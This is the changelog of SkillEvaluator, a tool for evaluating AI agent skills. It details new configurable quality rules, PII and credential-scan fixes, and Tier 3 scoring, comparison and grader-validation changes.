# Changelog

All notable changes to SkillEvaluator are documented in this file.

## Unreleased

### Added

- Configure the Tier 1 frontmatter name format check with `correctness.name_format`
  in `--quality-config`. The 15-point default, allowed characters and HIGH finding
  stay the same. Set `points: 0` to skip this quality rule without changing schema
  validation. The packaged `quality_config` digest changes. Existing custom
  configurations keep their digest.

- Configure the Tier 1 `metadata.author` and `metadata.tags` warnings with
  `correctness.metadata_author` and `correctness.metadata_tags` in
  `--quality-config`. The default five-point deduction, messages, suggestions
  and matching behavior stay the same; set `points: 0` to turn either rule off.
  The packaged `quality_config` digest changes once; existing custom
  configurations keep their digest.

- Configure the guide-only minimum number of non-blank manifest lines with
  `correctness.guide_length` in `--quality-config`. The default threshold of
  20 lines, 15-point deduction and finding wording stay the same. Set
  `points: 0` to turn the warning off. The packaged quality-config digest
  changes once; existing custom configuration digests remain unchanged.

- GitLab projects with instance or shell runners can extend the shared
  template to run isolated, locked CLI environments and collect reports
  from independent tier jobs. Projects supply their own evaluation adapter.

- `tier3 evaluate-plugin` and `validate` accept `--skip-skill-deps` to skip
  automatic pip and apt installs from staged skills in all bundle arms.
  Set `plugin.skip_skill_deps: true` in `evals/config.yml` for repeat runs.
  `--install-skill-deps` overrides the setting.
- The custom grader guide shows how identical arm means can yield a gain,
  a tie, a loss or no paired score in `tier3 import-metrics`.

- Added a revenue retention example whose Tier 3 grader reports three related
  rates as custom metrics and expects "not assessed" when an input is missing.
- Added a shared answer key example with an offline Tier 3 grader that
  separates score winners from recorded reviewer decisions.
- `cometapi` provider for CometAPI: set `SKILL_EVAL_LLM_PROVIDER=cometapi` and
  `COMETAPI_API_KEY` to run Tier 1 LLM checks, Tier 2 analysis and embeddings,
  and model discovery against the fixed `https://api.cometapi.com/v1` endpoint.
  `tier3 validate-grader` and `--backend nemo-gym` use it for the judge at the
  same endpoint; Tier 3 Harbor agents do not accept it, so use the
  `openai-compatible` recipe for them. The provider is used only when selected
  explicitly: `COMETAPI_API_KEY` does not take part in auto-selection or turn
  on Tier 1 LLM checks by default.

- Run `python scripts/audit_grader_trajectories.py SUITE_DIR` from a checkout
  to find repeated grader steps across cases, including reformatted files
  and consistent tool call ID changes.

- Set `SKILLEVALUATOR_TIER2_LARGE_SKILL=1` to compare up to 512 eligible
  files and 2,048 chunks in one standalone Tier 2 scan. The default limits
  remain 256 files and 1,024 chunks. Wider embeddings can lower both chunk
  ceilings.
- Configure the Tier 1 Windows-style path warning with
  `correctness.windows_paths` in `--quality-config`. The default ten-point
  deduction, message, suggestion and matching behavior remain unchanged;
  set `points: 0` to turn the rule off. The packaged `quality_config`
  digest changes once; existing custom configurations keep their digest.
- `doctor --tier 1` and `health-check --tier 1` accept `--no-download`, which
  reports a missing SkillSpector or Gitleaks as not installed instead of
  downloading it. Without the flag they set it up as before.
- Configure the Tier 1 README-link warning with `correctness.readme_link` in
  `--quality-config`. It defaults to a five-point deduction when `SKILL.md`
  links to the skill's `README.md`. Set `points: 0` to turn it off.
  Scores, deductions, severities and `finding_id`s do not change. The packaged
  `quality_config` digest changes once. A custom file keeps its digest.
- `--llm-verify` can run on a local `claude` login. With
  `SKILLSPECTOR_PROVIDER=claude_cli` and no API-key provider configured, it
  uses the same login as `--llm`; a configured provider is used instead. The
  CLI starts with no tools, MCP servers or settings, and is refused in CI. A
  missing, logged-out or failing CLI leaves the scan incomplete.
  `opencode_cli` still needs an API-key provider for `--llm-verify`.

- `tier3 import-traces` compares outcomes, final outputs, tool calls and
  results on skipped duplicate inputs with the first retained candidate.
  Review differences in the dry run or `candidates.json` before promotion.

- Add `discoverability.name_convention` to the `--quality-config` file. It sets
  `points`, `message` and `suggestion` for the check that a skill's folder name
  starts with a lowercase letter and has only lowercase letters, digits, hyphens
  and underscores. The pattern stays in code, and `points: 0` turns the rule off.
  Scores, deductions, severities and `finding_id`s do not change, because the
  packaged message and suggestion are the same. The packaged `quality_config`
  digest changes once. A custom file keeps its digest.

- Add an opt-in `correctness.competing_output_formats` rule to the
  `--quality-config` file. With points, the quality check reports two
  neighbouring instructions in `SKILL.md` that each allow only one output
  format and name different ones, such as `Return only JSON. Return only XML.`
  The rule compares English wording only and makes no model call. It skips
  conditions, priorities, code and quoted text, and gives at most one LOW
  finding per skill. The packaged rule has `points: 0`, so scores, findings
  and `finding_id`s do not change until a custom file turns it on. The
  packaged `quality_config` digest changes once. A custom file keeps its
  digest.

- `tier3 validate-grader` now reports when repeated Accuracy judgments
  fail different criteria at the same score. The JSON report counts each
  combination of failed criteria by case. Qualification gates are unchanged.

- `tier3 validate-grader` reports repeated sources and trajectory files
  among selected cases and overlap with tuning data, including during
  `--check-suite`. Qualification decisions are unchanged.

- `tier3 import-traces` accepts `agent: "antigravity"` with an Antigravity CLI
  `transcript.jsonl` as `agent_log`. The prompt is the request inside the
  `<USER_REQUEST>` envelope, without the metadata blocks. Tool calls are listed
  with their JSON-encoded argument values decoded and the path or command
  first. A planner step that ended in an error does not replace the last
  answer. A log with more than one user turn gets a `multi-turn agent log`
  warning, because the prompt and the observed output can come from different
  turns. A log with no completed Antigravity planner step, such as one whose
  only planner record ended in an error, gets the
  `unsupported agent log format` warning.

- Scans that run SkillSpector's LLM stage (`--llm`, or `tier1` with a
  configured provider) now keep SkillSpector's meta-review verdict on each
  finding as `metadata.llm_review_outcome`, such as `confirmed`,
  `low-confidence` or `disagreed`, and `metadata.llm_review_confidence` in the
  JSON and SARIF reports. A finding that both stages report keeps its static
  copy and takes the LLM-stage verdict. When several LLM-stage copies match
  it, it takes the outcome and confidence of the one copy that least suggests
  dismissing it. The fields are annotations only: severity and the scan result
  do not change, they are separate from `--llm-verify`, and a `disagreed`
  verdict is not a waiver.

- `tier3 compare-versions --json` now reports the evidence digest of each
  resolved run. Pass both independently saved values with `--expect-evidence`
  to withhold the verdict if a retained comparison input changed. The command
  scores the same reward rows it checked.

- `tier3 compare-versions --fail-on-regression` gates CI on a skill-version
  regression. After printing the usual table or `--json` output, it exits `1`
  and writes the reason to stderr when any agent's overall score dropped
  (overall score only, any drop), when the comparison is unavailable, when
  `--current` and `--prior` resolve to the same run, or when `--current latest`
  skipped a newer run that has no completed result. Without the flag,
  available comparisons still exit `0` and unavailable ones exit `1`. The
  output now names the resolved current run (`current_run_id` in the JSON),
  and with `--prior latest` the JSON keeps `rejected_candidates`, the runs it
  skipped.

- Add the last four Efficiency rules to the `--quality-config` file, so all
  eight Efficiency rules are configurable. Each sets `points`, `message` and
  `suggestion`, and `points: 0` turns it off. `efficiency.line_repetition`
  adds `min_unique_ratio` (packaged `0.7`), `efficiency.list_format` adds
  `headings`, separate from `action_verbs.headings`, and
  `efficiency.non_doc_reference` adds `suffixes`. `efficiency.nested_references`
  has no other settings. Scores do not change. The line-repetition message
  now appends the share of unique lines and the minimum, as in `High line
  repetition detected: 63% unique lines, minimum 70%`, so its `finding_id`
  now changes with the measured share: an edit that moves the share by a
  whole percent gives the finding a new `finding_id`, as for the token
  budget. The other three rules keep their messages and `finding_id`s. When
  several files in `references/` qualify, the nested-reference and non-doc
  findings now name the first in name order rather than in the file
  system's listing order, so the named file and the `finding_id` no longer
  depend on the machine. The packaged `quality_config` digest changes once.
  A custom file keeps its digest.

### Changed

- The Tier 1 rubric judge now follows the Tier 3 single-answer rule.
  A second answer (including one on a fence's opening line), an unclosed
  bracket, a top-level list, a duplicate key or `NaN` prompts one retry.
  If the second reply also cannot be parsed, evaluation fails with
  `llm_unavailable` and no score.
- Generated tasks and new Harbor starter tasks give the agent 900 seconds
  per attempt, up from 300. Existing task files keep their authored limits.
- `--max-cases` now limits task preparation. Bundle runs sample across
  member skills and negative controls, using the same cases in every arm.

- `harness-check` and the harness step of `validate` no longer repeat work for
  every pair of skills in a folder: each description is split into words once
  and each shared folder is listed once. Checking a folder of 554 skills
  takes about 11 seconds instead of 39. Results are unchanged.

### Fixed

- `harness-check --harness-version` with an empty `--harness-profiles` folder now reports
  that the folder holds no profiles, instead of `unknown harness ...; choose from` with
  an empty list.
- The Tier 1 license check now also fails when a blocked license appears
  after a file pointer separated by punctuation, such as
  `See LICENSE.txt, GPL-3.0-only` or `Refer to ./LICENSE, GPL-3.0-only`.
  Previously only licenses before the pointer or in parentheses were caught,
  so those values passed when the file was missing or allowed.
- The PII scan no longer reports a four-part number with one- or two-digit
  parts directly after a standard's number, `clause` or `§`, such as
  `ISO 13485 7.5.9.2`, `clause 7.5.9.2` or `§ 7.5.9.2`, as a public IP address.
  An address that follows other words, as in
  `ISO 13485 audit server: 8.8.8.8`, is still reported.

- Tier 3 script checks no longer read shell comments as commands. A script named
  only in a comment, as in `ls scripts # later: lint && python scripts/run.py`,
  got full `script_execution` credit, and `script_invoked` passed. A quote in a
  comment, as in `# let's run it` before `python scripts/run.py`, or a `<<` in
  one, lowered the credit for a script that ran to 0.75. Scores can change in
  both directions. A comment after a command substitution or a `${...}` other
  than a plain variable is read as before. The workflow order check now also
  reads the lines after a comment line in a `bash -c` text.

- `harness-check --json FILE` now prints an error naming the path when the
  file cannot be written, instead of a Python traceback.

- Tier 1 reports an MCP server of a Claude Code plugin that has a `url` but no
  `type` (HIGH `mcp_transport_missing`). Claude Code reads it as a stdio server
  and does not load it, and it refuses the whole plugin when the server is
  inline in `plugin.json`. Such a plugin passed before. A Tier 3 run of it now
  stops for every agent with `plugin policy blocks runtime evaluation:
  mcp_transport_missing`. Add `"type": "http"` or `"type": "sse"`.

- The PII scan no longer reports a 16-digit number that starts with `0` or `1`,
  such as the epoch-microsecond timestamp `1759178010641129`, as a credit card
  number. Numbers that start with `1946`, a card range used in Indonesia, are
  still checked.

- Tier 3 Harbor Dockerfiles strip inline `#` comments from `apt-packages.txt`
  when building task, base, and default environment images. Previously, an
  inline comment such as `jq=1.7 # JSON` was interpolated into the shell-form
  `RUN apt-get install` line, commenting out any packages sorted after it and
  the trailing `&& rm -rf /var/lib/apt/lists/*` cleanup.

- The plugin MCP check accepts `"type": "streamable-http"` in the `.mcp.json` or
  manifest of a Claude Code plugin, where it is an alias for `http`. It was a
  HIGH `mcp_transport_invalid` finding, although the server works.

- The PII check no longer reports an API route in a web URL, such as
  `https://gmail.googleapis.com/gmail/v1/users/me/messages`, as a macOS home
  folder. It was a HIGH `personal_paths` finding and failed the check. Only a
  lowercase `/users/` in the path of an `http://` or `https://` URL is skipped:
  `/Users/` in a URL, an email address after `/users/`, a route without its host
  and a `file://` URL are still reported. A personal path after such a URL used
  to be hidden and is reported now. A `--pii-waivers` entry for such a route now
  matches no finding, so it is reported as a LOW `stale-pii-waiver` and can be
  removed.

- The PII check no longer reports `author.email` in the manifest of the plugin
  it scans, such as `.claude-plugin/plugin.json`. `agent_plugin.yaml` requires
  that field, so a bundle with a real address could not pass. The same address
  anywhere else, or in the manifest of a plugin in a subfolder, is still reported.

- The PII check no longer reports a database URL whose password is a name in
  square brackets, such as `[YOUR-DATABASE-PASSWORD]` in the connection strings
  of Supabase, or is masked as `****`. It now reports a password that goes on
  after a variable and an "@", such as `$DB_PASSWORD@hunter2@db.internal`.

- The `unicode` check no longer reports an ordinary emoji such as ⚠️ as an
  isolated invisible character, with the advice to remove it. One variation
  selector (`U+FE0F`) directly after an emoji, or in a keycap such as 1️⃣, is
  how that emoji is written. A second selector, any other selector, and a
  selector next to other invisible characters are still reported.

- GitHub annotations report zero checked skills when every check is skipped
  or does not apply. A catalog run still counts every skill.

- The Tier 2 skip message in `validate` now says to install
  `skillevaluator[tier2]` the same way you installed SkillEvaluator,
  instead of the unsupported `make install EXTRAS=tier2`.

- Tier 3 `--compare-to` and `compare-versions --prior latest` now withhold
  the comparison if the selected prior evidence changes before scoring.
  Replacing a run under the same ID could reverse a regression verdict.

- Tier 1 schema and harness checks now recognize "This skill should be used
  when ..." as a description trigger. Previously, descriptions using that
  phrase needed another recognized trigger, such as "when the user".

- The bundled `task-list` helper rejects starting a second task while one is
  already in progress, keeping the one-active-task workflow its skill describes.

- Tier 3 tool efficiency counts web searches, page fetches and Codex
  `view_image` calls as work. `WebSearch`, `WebFetch` and Codex
  `web_search_call` and `web_search` were counted as wasted, so a skill that
  researches on the web lost credit for every lookup. Affected
  `skill_efficiency` scores rise.

- The base install can now create datasets with `--no-llm`, validate them
  and scaffold Tier 3 tasks without importing the optional Harbor backends.
  When Harbor is missing, `validate` and `tier3 interact` show how to install it.
  Combined validation skips live evaluation without writing a starter dataset.
  The JSON report uses `tier3_extra_missing` when Harbor is absent and
  `harbor_import_error` when an installed Harbor fails to load. In both
  cases Tier 1 still runs.

- Tier 3 tool efficiency no longer counts a command as wasted because its
  text contains a help, version, lookup or install word. Comments,
  here-document bodies and quoted text are data, so writing
  "revenue rose, which is above plan" to a report or commenting inline Python
  counts as work. Commands that run `which`, `pip install`, `--help` and the
  like stay wasted, also in most `sh -c` and `$(...)` commands. Affected
  `skill_efficiency` scores rise.

- Tier 3 flags standard metrics whose per-attempt and per-case lift have
  opposite signs. Other differences appear in `--verbose` and `lift.json`.
  Published scores and verdicts stay the same.

- Tier 2 Markdown deduplication recognizes top-level ATX headings with up to
  three leading spaces and keeps heading-like text in HTML blocks and nested
  containers within its surrounding section. Evidence line ranges stay accurate.

- A placeholder password in one skill, such as `postgresql://user:pass@host`, no
  longer leaves every skill of a CI run without a report. Credential redaction
  took the letters for a part of report fields and statuses such as `passed`.

- The PII check no longer stops with `Credential redaction patterns exceed their
  limit` for a skill with about 100 Oracle or 350 H2 connection strings. Reports
  for such a skill also keep ordinary words of the connection readable.
- Tier 3 `evaluate_qualification` rejects reports whose observations disagree
  with the selected reference labels or declared repeats, or whose available
  policy rates disagree with the recorded verdicts. Reusing case IDs after
  swapping labels could previously carry a passing result forward.
- CI scans skills with a large `skill.oms.sig` signature again. The credential
  preflight read its one long line and stopped the whole run, so no skill got a
  report. No report quotes that generated file.
- A skill with a private key example whose body is `REDACTED` no longer keeps the
  reports of a CI run from being published.
- A file with a line over 8,192 characters, such as an SVG with an embedded image,
  no longer stops a CI run without reports. The limit is now 65,536 characters.
- When a skill makes the credential preflight stop a CI run, the error gives the
  reason and the number of the skill, such as `Skill 12 of 44, sorted by path`.
  Tier 2 and Tier 3 give the reason for the skill too.
- The PII check no longer reports a quoted value as a hardcoded secret when it is
  only a variable, such as `PGPASSWORD="$POSTGRES_PASSWORD"`, `"{{ db_password }}"`
  or `"<database_password>"`, or a reference to a secrets manager, such as
  `"op://vault/item/field"` or `"projects/<project>/secrets/<name>"`. It failed the
  skill as a CRITICAL. A value that is partly literal is still reported.

- NeMo Gym leaves only the affected attempt unscored when a verifier
  reward contains a non-finite number or an integer outside the JSON
  safe range, even in nested data. Later attempts still count.
- Python API callers can reuse a finding across validation results.
  `ValidationResult.add_finding()` keeps `fail_on_medium` and `fail_on_low`
  local to the result that applies them, including after recalculation.
- Tier 2 embedding frontmatter extraction now rejects whitespace-only `name`
  and `description` fields as missing (`missing_name_or_description`) instead
  of indexing or accepting them as valid explicit skills.
- Report links for HTTPS remotes keep scoped paths, queries and fragments.
  Links to subdirectories put the branch and directory before the query
  and fragment. Reports omit sign-in details, accept uppercase `HTTPS://`
  and use the local path for missing hosts, invalid ports or ambiguous `@` signs.
- Tier 3 shared and per-task builds now join continued Python requirements and ignore inline comments while preserving URL fragments.
- Claude Code can load plugins natively through a compatible gateway. `auto`
  falls back to wrapper loading when a route has no native adapter.
- Tier 3 withholds shared-metric pass@k differences and the exact McNemar
  test when rescoring removes an early pass or a run budget cuts retries
  short and the missing attempts could still change the outcome.
  Each arm keeps its original pass rate.
- Tier 3 Harbor compares named custom metrics on equally weighted shared
  cases in live runs and version comparisons. Reports leave lift unavailable
  when the two arms score the metric on disjoint cases.
- Each custom metric in `tier3 compare-versions --json` and
  `prior_version_comparison` now has `paired_cases`, the number of cases that
  both runs scored. A metric that the runs scored on disjoint cases has only
  `paired_cases: 0`, without `current`, `prior` or `delta`.

- When agent timeouts leave comparable cases, reports show a partial
  verdict, pass rates and lift with paired coverage. The missing attempts
  remain visible and the run stays ineligible for publication.
- An agent kept by `--tolerate-baseline-timeouts` no longer has a partial
  comparison in `result.json`, `statistics.json` or the canonical JSON
  payload. As the tolerance warning says, its baseline and uplift are not
  reported.

- Direct calls to `parse_retry_after` return the fallback delay for non-finite
  values. On plain mappings, `extract_retry_after` now matches the
  `Retry-After` header name regardless of case.
- Embedding requests now use a 30-second read timeout per attempt and retry
  at most once by default. A scan can send several batches. Set a separate
  job timeout to bound the whole scan.

- NeMo Gym staging now ignores table headers and keys inside multiline
  `task.toml` strings, and triple quotes inside comments or single-line strings.
  Native tasks with `--override-memory-mb` no longer fail, and the timeout
  multiplier always scales the build timeout.

- The PII scan reports credential formats that it passed as clean: GitHub
  fine-grained, OAuth, app user and refresh tokens, the roughly 520-character
  GitHub App installation tokens, Discord webhooks with a 19-digit ID (every
  webhook created since July 2022), a `discordapp.com` or versioned API URL, and
  Slack webhooks with longer workspace or service IDs. A skill that contains
  one now fails. The 40-character `ghs_` finding is now described as a GitHub
  App installation token instead of an OAuth token, so its `finding_id`
  changes once.
- `pii-scan` no longer stops with a traceback, and the reusable CI workflow no
  longer withholds its results, when a skill contains a JWT or another
  credential longer than 512 characters. The value is reported and masked.
- Tier 3 version comparisons and baseline reuse now check the saved reward row
  count before scoring a retained run. A missing step could previously turn a
  regression into an apparent improvement even when every attempt was present.

- Tier 3 bootstrap intervals and their zero-crossing warnings stay the same
  when paired cases are renamed. New calculations can change bounds, precision
  labels, zero-crossing warnings and the ladder’s integration verdict.
  Saved reports retain their stored bounds. Scores and point estimates stay the same.

- `tier3 <skill>` now rejects `--compare-to` with `--skip-with-skill` before
  generating a starter dataset. In local mode, both the shortcut and
  `tier3 evaluate --autopilot` check the installed agent CLI version against
  the selected model before making a paid generation request.
- Tier 3 plugin reports now count Codex MCP calls and OpenCode tool errors
  even when a JSON string contains U+2028, U+2029, or U+0085.
- Tier 1 now locates SkillSpector TP4 findings at the scanned helper or
  code block when older reports point to `SKILL.md:1` and include a valid
  source range. A mismatch stays in scope even if the code is in a guide.
  The corrected location changes the occurrence ID. The finding ID stays stable.
- `tier3 validate-grader` now stops if a trajectory changes between label
  validation and an attempt, or if any suite file differs when the report
  is built. This prevents reporting grades against a different suite.

- The NVIDIA Build bridge now reports a reply that hit the output-token limit or
  a content filter as cut off (`max_tokens` or `refusal` on Messages,
  `response.incomplete` on Responses) instead of as a finished answer. An agent
  whose model keeps hitting the limit or the filter now stops with an error
  instead of finishing on a partial or empty reply.
- Bundle validation and evaluation reject a non-boolean `should_trigger` in any dataset row before starting an agent, matching single-skill validation.
- Multi-agent Tier 3 findings reports now rank agents that have validated
  not-applicable (`N/A`) metrics, such as `behavior_check` when a dataset omits
  assertions or `accuracy` and `goal_accuracy` when it omits `expected_output`,
  so `findings.json`, terminal findings panels, and suggestions follow the
  canonical best agent instead of being skipped or falling back to a lower-scoring
  custom-only peer. Unvalidated missing metrics and ineligible metrics such as
  `security` continue to be rejected.
- Whitespace-only `SKILL_EVAL_EMBEDDING_PROVIDER`, `SKILL_EVAL_EMBEDDING_API_KEY`,
  and `SKILL_EVAL_EMBEDDING_BASE_URL` values now fall back the same way empty
  values do: `openai-compatible` falls back to `SKILL_EVAL_LLM_API_KEY` and
  `SKILL_EVAL_LLM_BASE_URL`, `openai` falls back to `OPENAI_BASE_URL` or the
  default OpenAI endpoint, and surrounding spaces on real values are stripped.
- `tier3 validate-grader` now checks category minima against cases with a
  label for at least one required metric. If too few cases qualify, the
  preflight stops before provider access or verifier attempts.

- `tier3 validate` now explains that negative cases count toward dataset size
  even when `custom_only` skips the standard check for unwanted skill activation.
  This coverage note leaves `--strict` exit codes unchanged.
- `tier3 validate-grader` rejects per-step Behavior labels for blank or
  placeholder requirements that the verifier skips. This prevents later
  judgments from being compared with the wrong labels.

- Tier 3 activation reports now leave failed target lookups and reads unknown
  unless another call establishes invocation. A failed attempt can still fail a
  negative control. Native `Skill` calls must match the full skill name to earn
  activation and routing credit. Declared alternates keep their partial credit.
  Workflow grading respects the order of native calls and excludes copied history.
- Tier 2 Markdown duplicate findings end their reported line ranges on the last
  line of the matched text, excluding trailing blank lines.
- Tier 3 scores an attempt when `python` was missing and `python3` did its job
  more than five commands later, or the other way around. That far away, the
  command must run the same script or module, and its exit code must show that
  it worked. Such an attempt was left unscored as `environment_invalid`, and the
  run failed.
- Tier 3 no longer counts a Claude Code command as a success when it only
  started in the background.
- The quality score no longer reports "Description uses first/second person" for
  words inside these quotation marks: `"…"`, `“…”`, `«…»` or `「…」`. A
  description such as `Use when the user says "configure my build"` quotes a
  user request but lost 15 Discoverability points. The same words outside
  quotation marks are still reported, and so are words in single quotes, since
  a single quote can be an apostrophe. A straight quote right after a digit, as
  in `5"`, is an inch mark and opens no quotation. A `“`, `«` or `「` that is
  never closed hides nothing. A quotation may hold others of its own kind, as
  in `«a «b» c»`, if they hold none themselves. The plugin quality score
  follows the same rule.
- The quality score checks the words between two quotations in the `»…«` style
  used in Danish and German. In `Use when the user says »fix the build« and I
  can run »make test«`, the `«` that closes the first quotation was read as
  opening a `«…»` quotation that ended at the next `»`, so `and I can run` was
  skipped and "Description uses first/second person" was not reported. A `«`
  now opens a quotation only at the start of the description, after a space,
  or after `(` or `[`. The plugin quality score follows the same rule.
- Context deduplication reads Python scripts that start with a UTF-8 byte order
  mark. It skipped them without a message at the default log level, so repeated
  docstrings were never compared. It also missed a Markdown heading directly
  after the mark.
- `report-diff` now exits 2 without overwriting either input report when
  `--json` points to the same file as `BASE` or `NEW`.
- Tier 3 early stopping and coverage now use the same four-decimal attempt
  score as pass@k. Runs report conflicting collection settings as errors.
  Reuse and version comparisons reject missing or conflicting attempt policies
  and published pass decisions that disagree with the retained rewards.

- `--timeout-multiplier` and `harbor.timeout_multiplier` now scale the
  120-second limit for `harbor.pre_agent_setup` and its alias `setup_commands`.
  A multiplier of 2 gives setup 240 seconds before the agent starts. A value
  below 1 can shorten setup too. For example, 0.5 gives setup 60 seconds.

- Tier 3 dataset generation no longer adds SkillEvaluator's package folder to
  `sys.path`. After a call from Python, a program's own top-level modules such
  as `utils` or `models` could resolve to SkillEvaluator's.

- `tier3 migrate-dataset` now reports the entry and field when invalid routing
  labels, assertions or script references would fail strict validation. Both
  preview and write stop before producing a dataset.

- Tier 1 dead-link check resolves `${CLAUDE_SKILL_DIR}/...` links against the
  skill's own folder, so a skill that links its own `guide.md` no longer fails.
  This also applies to skills in a bundle, and `rubric-eval` follows these links.
  A missing target, or a path that leaves the skill folder, is still reported.
- Tier 3 reserves `OPENSSL_*` settings for the operator. Harbor evaluations
  check [runtime environment settings](docs/configuration.mdx#blocked-runtime_env-names)
  before backend preflight, including references with Windows variable names.
  In local mode, `tier3 evaluate` reports an invalid setting before offering to install an agent CLI.
- `init-harbor-task` and `init-custom-grader` now report invalid input as a
  single `Error:` line instead of a Python traceback, for example two eval
  datasets, an `evals/config.yml` that cannot be read or an `evals/` folder
  they cannot create or write to, and for `init-harbor-task` an eval dataset
  that cannot be read, a skill folder without `SKILL.md`, an invalid case id
  or an invalid dataset entry. An existing Harbor case or custom grader without
  `--force` is reported the same way, on stderr instead of stdout. A file named
  in the message is the skill's own, not the temporary copy of `evals/` that
  the command works in, and a line break in user input, such as a config key,
  is escaped so the message stays on one line. The exit code stays 1 and
  nothing is written. `init-custom-grader` now reads an existing
  `evals/config.yml` the way `init-harbor-task` does, so it also refuses one
  that repeats a key, where it used to exit 0, keep the last value and
  rewrite the file without the other. Remove one of the two keys; `tier3 PATH`
  already refused such a file. When the eval dataset cannot be parsed,
  `init-harbor-task`, `tier3 PATH` and `tier3 interact` now start the message
  with its name, such as `evals/evals.json:`.
- The Tier 1 license check identifies a BSD 2-Clause or 3-Clause license file
  that never says "BSD", as the license template has no title. Such a file used
  to fail as `License 'Proprietary' is not allowed` when it said "All rights
  reserved", and as a license file that could not be identified otherwise. The
  file has to be the license text and nothing else, below copyright lines
  without the word "license" or the name of a blocked GPL, MPL, EPL or Creative
  Commons license. With a project title, another condition or another license
  text in it, it is read as before. Other words on a copyright line, such as
  `SSPL-1.0`, and the names in the text are not checked.
- Tier 1 no longer warns that a package in `requirements.txt` is unpinned
  when its version constraint is on a continuation line, and it now warns when
  the only `=` after the package name is in a pip option such as `--hash`.
- Script lint and the Reliability error-handling check no longer treat a
  package's `__init__.py` in `scripts/` or `tools/` as a command-line script. An
  empty one used to get three script lint findings (`flat_script`,
  `missing_shebang` and `no_input_validation`) and lose 5 Reliability points with
  "Scripts may lack error handling: `__init__.py`".
  Script lint still checks it for deep nesting and magic numbers.
- Script lint no longer reports `flat_script`, `missing_shebang` or
  `no_input_validation` for a helper such as `scripts/_utils.py` that another
  script in the same directory imports. A helper with an
  `if __name__ == "__main__"` block can also be run, so it is still checked.
- Script lint no longer reports `magic_numbers` for a value made only of
  literals, arithmetic on them and literal tuples, lists, sets or dicts and
  assigned to an UPPER_CASE name, or to several by unpacking, at module or
  class level, such as `TIMEOUT = 30`, `SECONDS_PER_DAY = 24 * 60 * 60`,
  `RETRY_DELAYS = (1, 2, 4)` or `WIDTH, HEIGHT = 800, 600`, including one
  under an `if`, `try`, `with` or loop block at that level. The finding
  suggests extracting magic numbers to named constants, but doing so kept the
  finding. A raw number elsewhere is still reported, including an UPPER_CASE
  assignment inside a function, a value that uses a name or a call, such as
  `TIMEOUT * 60` or `bytearray(4096)`, and an unpacking with a lowercase
  name, such as `TIMEOUT, retries = 30, 5`.
- Tier 1 quality failures now show extra decimals when a score such as
  69.975 would round up to the required 70. If six decimals still hide the
  difference, the message says the score fell short before rounding. Scores,
  grades and pass/fail decisions are unchanged.

- Tier 3 version comparisons withhold all agent deltas when any selected
  agent in the current run never activated the skill on positive trials.
  The regression gate exits 1 with an unavailable comparison. A prior
  that never activated remains eligible so trigger repairs can be measured.

- Tier 3 version comparisons and baseline reuse now verify saved reward contents
  against the digest saved in the run. This catches inconsistent restores.
  Detecting edits to both the rewards and the digest requires an independent
  record. Older runs without a digest need a fresh evaluation for comparison or reuse.

- Tier 3 `--compare-to latest` and `compare-versions --prior latest` now
  require a shared kind of revision evidence (skill digest, source commit,
  or source content digest). Comparing a commit to a content digest could
  hide a regression against an earlier version.
- Dimension reasoning no longer rounds a score or lift onto the threshold it
  missed. A 0.3958 Effectiveness score read "Scored 0.40 — FAIL, below the
  0.40 threshold", and a 0.0458 lift read "roughly flat (lift +0.05)" next to
  a +0.05 pass line. Such values now get the extra decimals they need
  ("Scored 0.396", "lift +0.046"), up to six, and past that name their side
  of the line ("Scored <0.40"). Values away from a threshold print as before.
  Scores and verdicts are unchanged.
- Tier 3 attempt fail reasons and behavior warnings no longer round a score
  onto the threshold it missed. An attempt with an overall score of 0.497
  used to read "overall score 0.50 below pass threshold 0.50" in the
  terminal, BENCHMARK.md and the HTML report; it now reads "overall score
  0.497 below pass threshold 0.50". A score that rounds to the same two
  decimals as its threshold is printed in full, such as 0.4967 or
  0.9999999999999999, and goal accuracy, security and behavior scores just
  under 1.0 are printed the same way. The pass threshold in that reason is
  no longer rounded either, so `--pass-threshold 0.554` prints as 0.554
  instead of 0.55. Scores and verdicts are unchanged, and the score columns
  in the terminal and BENCHMARK.md still show two decimals.
- Tier 3 reports preserve the configured attempt pass threshold, including
  zero. A cutoff of `0.625` appears as `0.625` in pass@k and `62.5%` in the
  benchmark notes. The terminal Cases table and HTML Attempt Details now
  distinguish `0.6249 FAIL` from `0.625 PASS` at that cutoff. The Failed cases
  table in `BENCHMARK.md` also preserves the failing score of `0.6249`.
- Tier 3 dataset generation now recognizes a helper module that uses a type
  alias statement (`type Row = ...`) or wraps an import in `try`/`except*` as
  import-only, so it is no longer picked as a case's `expected_script` over a
  script that the skill runs. A call, `argv` read or main guard inside a
  `try`/`except*` block still marks the file as a script.
- Tier 3 dataset generation now treats a helper module whose top-level `with`
  block only defines names, such as
  `with contextlib.suppress(ImportError): import yaml`, as import-only, so it
  is no longer picked as a case's `expected_script`. A bare call statement in
  the block, an `argv` read or a call to a function from the same file in the
  block or its context managers, or a block whose body defines nothing (only
  `pass` or constants, such as `with subprocess.Popen([...]): pass`) still
  marks the file as a script.
- Script lint's `deep_nesting` check now counts `match` statements and
  `try`/`except*` blocks as nesting levels, as it does `if` and a plain
  `try`. Code nested inside them was measured one level too shallow per
  block, so a script past the depth limit could pass without a finding.
- JUnit reports keep distinct case names when multiple check groups share a validator name.

- Script lint no longer counts each `elif` as one more level of nesting. A
  flat `if`/`elif` chain with seven branches used to report `deep_nesting`
  at depth 7; it is now depth 1. An `if` inside an `else:` block still counts
  as nested.
- `compute_dimensions_deterministic` (also the dimension judge's fallback)
  no longer reports a dimension as 0.0 and FAIL when the with-skill arm
  scored none of its evaluators. Such a dimension now has no score, lift or
  verdict (`None`), and keeps its baseline when the baseline arm scored, as
  in the Tier 3 report. A real 0.0 still fails.
- `compute_dimensions` and `DimensionJudge` no longer tell the model
  `with_skill=0.00` for an evaluator that was not scored. The prompt now says
  `N/A`, and a real 0.0 still reads `0.00`. A dimension with no with-skill
  score now has no score or verdict (`None`) whatever the model replies, as in
  `compute_dimensions_deterministic`. If a payload has such a dimension and the
  reply does not name exactly the five dimensions, all five fall back to
  deterministic scores. A value that is not a number, such as `"error"`, or an
  evaluator entry that is not a mapping also reads `N/A`; either used to make
  all five dimensions skip the model. NaN, infinity and booleans no longer
  count as scores, with or without the LLM. `compute_dimensions_deterministic`
  used to report NaN as FAIL, and infinity and `True` as PASS, and an integer
  too large for a float raised `OverflowError`. `compute_dimensions` no longer
  calls the model when no dimension has a with-skill score.
- The dependency audit now also reads `requirements*.txt` in a skill's `scripts/`
  and `tools/` folders. A vulnerable pin in `scripts/requirements.txt`, one of the
  files that Tier 3 installs from, was reported as "No dependency files found".
